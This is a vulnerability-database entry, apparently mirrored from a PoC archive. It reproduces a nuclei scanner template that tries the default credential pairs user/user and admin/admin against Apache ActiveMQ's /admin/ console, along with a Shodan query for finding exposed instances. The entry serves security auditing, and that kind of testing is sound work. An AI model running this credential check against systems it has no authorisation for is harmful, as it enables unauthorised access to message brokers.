---
title: 'activemq-default-login: Apache ActiveMQ Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache ActiveMQ
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/activemq/activemq-default-login.yaml
biupoc_url: https://poc.biu.life/ti/ScJil45GoBS2uuPCj66qNv_Wy_O5dH21IwY9XeC2puL0LuMye2Sx3dUBLjvspztO7l4UPZ7pKBDv0Ma_F2dNDFR5jA
references:
- https://www.acunetix.com/vulnerabilities/web/apache-activemq-default-administrative-credentials/
- https://activemq.apache.org/components/classic/documentation/getting-started
- https://userapps.support.sap.com/sap/support/knowledge/en/3299392
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/activemq/activemq-artemis-default-login.yaml
- https://www.tenable.com/plugins/nessus/81375
- https://activemq.apache.org/components/classic/documentation/security
- https://activemq.apache.org/components/classic/documentation/web-console
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/activemq/activemq-default-login.yaml
---

# activemq-default-login: Apache ActiveMQ Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ScJil45GoBS2uuPCj66qNv_Wy_O5dH21IwY9XeC2puL0LuMye2Sx3dUBLjvspztO7l4UPZ7pKBDv0Ma_F2dNDFR5jA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache ActiveMQ
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache ActiveMQ default login credentials were discovered.

## PoC

```yaml
id: activemq-default-login

info:
  name: Apache ActiveMQ Default Login
  author: pdteam
  severity: high
  description: Apache ActiveMQ default login credentials were discovered.
  reference:
    - https://github.com/apache/activemq-artemis/
  metadata:
    product: activemq
    vendor: apache
    max-request: 2
    shodan-query: title:"ActiveMQ Artemis Console"
  tags: apache,activemq,default-login,vuln

http:
  - raw:
      - |
        GET /admin/ HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    payloads:
      username:
        - user
        - admin
      password:
        - user
        - admin
    attack: pitchfork
    matchers:
      - type: word
        words:
          - 'Welcome to the Apache ActiveMQ Console of <b>'
          - '<h2>Broker</h2>'
        condition: and
# digest: 4a0a00473045022054c71cd884f6d849a055db07dde168c7e4ceee89b748b2228def833d51cfa846022100dff9d9eddaee049a80a32ea0af1d2909c00c0804381f7fd239853850ca576f81:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_activemq-default-login-apache-activemq-default-login.yaml`](../../pocs/2025/2025_activemq-default-login-apache-activemq-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/activemq/activemq-default-login.yaml
- https://www.acunetix.com/vulnerabilities/web/apache-activemq-default-administrative-credentials/
- https://activemq.apache.org/components/classic/documentation/getting-started
- https://userapps.support.sap.com/sap/support/knowledge/en/3299392
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/activemq/activemq-artemis-default-login.yaml
- https://www.tenable.com/plugins/nessus/81375
- https://activemq.apache.org/components/classic/documentation/security
- https://activemq.apache.org/components/classic/documentation/web-console
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/activemq/activemq-default-login.yaml
